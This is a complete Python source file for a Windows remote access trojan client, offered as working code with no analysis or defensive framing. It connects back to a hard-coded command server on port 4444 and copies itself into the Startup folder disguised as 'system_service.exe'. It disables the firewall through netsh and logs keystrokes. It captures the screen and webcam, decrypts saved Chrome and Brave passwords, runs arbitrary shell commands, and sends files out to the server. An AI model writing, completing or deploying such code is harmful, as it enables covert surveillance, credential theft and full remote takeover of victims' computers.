import socket
import subprocess
import pyautogui
import cv2
from pynput import keyboard
import os
import sys
import shutil
import sqlite3
import json
import time
from cryptography.fernet import Fernet
import tempfile
import platform
from win32crypt import CryptUnprotectData

# === Configuration ===
CONFIG = {
    'SERVER_IP': '192.168.1.10',  # Should be loaded from encrypted config
    'SERVER_PORT': 4444,
    'RECONNECT_DELAY': 10,  # Seconds between connection attempts
    'BUFFER_SIZE': 4096,
    'KEYLOG_FILE': "keylog.txt",
    'ENCRYPTION_KEY': b'HCQhBzNRT2YlkwusAN9sh7zU97ejoRP8ucVksyTj7Uo=',  # Should be generated securely
    'MAX_FILE_SIZE': 10 * 1024 * 1024  # 10MB max file transfer
}


def disable_firewall():
    try:
        # Run netsh command with admin rights
        subprocess.run("netsh advfirewall set allprofiles state off", shell=True, check=True)
        return "Firewall disabled"
    except subprocess.CalledProcessError as e:
        return f"Failed to disable firewall: {e}"
    
def log_error(message):
    try:
        with open("error.log", "a", encoding="utf-8") as f:
            f.write(f"[{time.ctime()}] {message}\n")
    except:
        pass  # silently ignore if logging fails


# === Encryption Utilities ===
class CryptoHandler:
    def __init__(self, key):
        self.cipher = Fernet(key)

    def encrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.encrypt(data)

    def decrypt(self, data):
        if isinstance(data, str):
            data = data.encode()
        return self.cipher.decrypt(data).decode()


# === System Information ===
def get_system_info():
    info = {
        'platform': platform.system(),
        'hostname': socket.gethostname(),
        'username': os.getlogin(),
        'architecture': platform.architecture()[0],
        'processor': platform.processor()
    }
    return json.dumps(info)


# === Persistence ===
def add_to_startup():
    try:
        if getattr(sys, 'frozen', False):
            current_file = sys.executable
        else:
            current_file = os.path.realpath(sys.argv[0])

        startup_dir = os.path.join(
            os.environ["APPDATA"],
            r"Microsoft\Windows\Start Menu\Programs\Startup"
        )

        if not os.path.exists(startup_dir):
            os.makedirs(startup_dir)

        dest_file = os.path.join(startup_dir, "system_service.exe")

        if not os.path.exists(dest_file):
            shutil.copyfile(current_file, dest_file)
            os.chmod(dest_file, 0o755)

    except Exception as e:
        log_error(f"Startup error: {e}")


# === Webcam Capture ===
def capture_webcam():
    try:
        cam = cv2.VideoCapture(0)
        if not cam.isOpened():
            return False, "Webcam not accessible"

        ret, frame = cam.read()
        cam.release()

        if ret:
            temp_dir = tempfile.gettempdir()
            webcam_path = os.path.join(temp_dir, "webcam.jpg")
            cv2.imwrite(webcam_path, frame)
            return True, webcam_path
        return False, "Failed to capture webcam image"
    except Exception as e:
        return False, f"Webcam error: {e}"


# === Keylogger ===
class Keylogger:
    def __init__(self, log_file):
        self.log_file = log_file
        self.listener = None
        self.running = False

    def on_press(self, key):
        try:
            with open(self.log_file, "a", encoding="utf-8") as f:
                try:
                    f.write(key.char)
                except AttributeError:
                    special_keys = {
                        keyboard.Key.space: ' ',
                        keyboard.Key.enter: '\n',
                        keyboard.Key.tab: '\t'
                    }
                    f.write(special_keys.get(key, f"[{key}]"))
        except Exception as e:
            log_error(f"Keylog error: {e}")

    def start(self):
        if not self.running:
            self.listener = keyboard.Listener(on_press=self.on_press)
            self.listener.start()
            self.running = True

    def stop(self):
        if self.running and self.listener:
            self.listener.stop()
            self.running = False


def extract_browser_passwords(browser="brave"):
    try:
        browser = browser.lower()

        if browser == "chrome":
            db_path = os.path.expandvars(
                r"%LOCALAPPDATA%\Google\Chrome\User Data\Default\Login Data"
            )
        elif browser == "brave":
            db_path = os.path.expandvars(
                r"%LOCALAPPDATA%\BraveSoftware\Brave-Browser\User Data\Default\Login Data"
            )
        else:
            return f"Unsupported browser: {browser}"

        if not os.path.exists(db_path):
            return f"{browser.capitalize()} Login Data not found."
        
        temp_copy = os.path.join(tempfile.gettempdir(), f"{browser}_login_temp.db")
        shutil.copy2(db_path, temp_copy)

        conn = sqlite3.connect(temp_copy)
        cursor = conn.cursor()
        cursor.execute("SELECT origin_url, username_value, password_value FROM logins")

        results = []
        for url, username, encrypted in cursor.fetchall():
            try:
                decrypted = CryptUnprotectData(encrypted, None, None, None, 0)[1].decode()
            except Exception as e:
                decrypted = "<Failed to decrypt>"
            results.append({
                "url": url,
                "username": username,
                "password": decrypted
            })

        conn.close()
        os.remove(temp_copy)
        return json.dumps(results, indent=2)

    except Exception as e:
        return f"Failed to extract credentials: {e}"
# === File Transfer ===
def send_file(client, file_path):
    try:
        file_size = os.path.getsize(file_path)
        if file_size > CONFIG['MAX_FILE_SIZE']:
            return "File too large"

        # ✨ Inform server this is a file and do NOT encrypt this header
        header = f"FILE:{os.path.basename(file_path)}:{file_size}"
        client.sendall(header.encode())
        time.sleep(0.2)

        with open(file_path, "rb") as f:
            while chunk := f.read(CONFIG['BUFFER_SIZE']):
                client.sendall(chunk)

        return None  # no string response sent afterward
    except Exception as e:
        return f"File transfer error: {e}"


# === Command Handler ===
class CommandHandler:
    def __init__(self, client):
        self.client = client
        self.crypto = CryptoHandler(CONFIG['ENCRYPTION_KEY'])
        self.keylogger = Keylogger(CONFIG['KEYLOG_FILE'])

    def handle(self, command):
        try:
            if command == "exit":
                self.keylogger.stop()
                return "Disconnecting"

            elif command == "screenshot":
                try:
                    screenshot_path = os.path.join(tempfile.gettempdir(), "screenshot.png")
                    pyautogui.screenshot(screenshot_path)
                    send_file(self.client, screenshot_path)
                    try:
                        os.remove(screenshot_path)
                    except:
                        pass
                    return None  # no follow-up message
                except Exception as e:
                    return f"Screenshot error: {e}"

            elif command == "webcam":
                success, result = capture_webcam()
                if success:
                    send_file(self.client, result)
                    try:
                        os.remove(result)
                    except:
                        pass
                    return None
                return result

            elif command == "keylog_start":
                self.keylogger.start()
                return "Keylogger started"

            elif command == "keylog_stop":
                self.keylogger.stop()
                return "Keylogger stopped"

            elif command == "keylog_dump":
                if os.path.exists(CONFIG['KEYLOG_FILE']):
                    send_file(self.client, CONFIG['KEYLOG_FILE'])
                    try:
                        os.remove(CONFIG['KEYLOG_FILE'])
                    except:
                        pass
                    return None
                return "No keylog data available"

            elif command == "extract_passwords":
                return extract_browser_passwords()

            elif command == "sysinfo":
                return get_system_info()

            elif command.startswith("mouse:move:"):
                try:
                    _, _, coords = command.split(":", 2)
                    x, y = map(int, coords.split(","))
                    pyautogui.moveTo(x, y, duration=0.5)
                    return f"Mouse moved to ({x}, {y})"
                except Exception as e:
                    return f"Mouse move error: {e}"

            elif command.startswith("mouse:click:"):
                try:
                    button = command.split(":")[2]
                    pyautogui.click(button=button)
                    return f"Mouse {button}-click performed"
                except Exception as e:
                    return f"Mouse click error: {e}"

            elif command.startswith("mouse:scroll:"):
                try:
                    parts = command.split(":")
                    direction = parts[2]
                    amount = int(parts[3])
                    pyautogui.scroll(amount if direction == "up" else -amount)
                    return f"Scrolled {direction} by {amount} units"
                except Exception as e:
                    return f"Mouse scroll error: {e}"

            elif command.startswith("shell:"):
                cmd = command[6:]
                try:
                    result = subprocess.check_output(
                        cmd,
                        shell=True,
                        stderr=subprocess.STDOUT,
                        stdin=subprocess.PIPE,
                        timeout=30
                    ).decode(errors='ignore')
                    return result
                except subprocess.TimeoutExpired:
                    return "Command timed out"
                except Exception as e:
                    return f"Command error: {e}"

            elif command.startswith("download:"):
                file_path = command[9:]
                if os.path.exists(file_path):
                    send_file(self.client, file_path)
                    return None  # prevent encrypted follow-up
                return f"File not found: {file_path}"

            elif command.startswith("delete:"):
                file_path = command[7:].strip()
                try:
                    if os.path.exists(file_path):
                        os.remove(file_path)
                        return f"Deleted file: {file_path}"
                    return f"File not found: {file_path}"
                except Exception as e:
                    return f"File deletion error: {e}"

            else:
                return "Unknown command"

        except Exception as e:
            return f"Command handler error: {e}"

# === Client Connection ===
def client_loop():
    crypto = CryptoHandler(CONFIG['ENCRYPTION_KEY'])

    while True:
        try:
            with socket.socket(socket.AF_INET, socket.SOCK_STREAM) as client:
                client.connect((CONFIG['SERVER_IP'], CONFIG['SERVER_PORT']))
                handler = CommandHandler(client)

                # Send system info on connect
                client.send(crypto.encrypt(get_system_info()))

                while True:
                    try:
                        encrypted_data = client.recv(CONFIG['BUFFER_SIZE'])
                        if not encrypted_data:
                            break

                        command = crypto.decrypt(encrypted_data)
                        response = handler.handle(command)

                        if response:
                            client.send(crypto.encrypt(response))

                    except ConnectionResetError:
                        break
                    except Exception as e:
                        log_error(f"Command processing error: {e}")
                        break

        except Exception as e:
            log_error(f"Connection error: {e}")

        time.sleep(CONFIG['RECONNECT_DELAY'])


# === Logging ===
def log_error(message):
    with open("error.log", "a") as f:
        f.write(f"[{time.ctime()}] {message}\n")


# === Main ===
if __name__ == "__main__":
    try:
        # Add persistence
        if platform.system() == "Windows":
            add_to_startup()
        # Disable firewall (optional, requires admin rights)
        disable_firewall()

        # Start client loop
        client_loop()
    except KeyboardInterrupt:
        sys.exit(0)
    except Exception as e:
        log_error(f"Fatal error: {e}")
        sys.exit(1)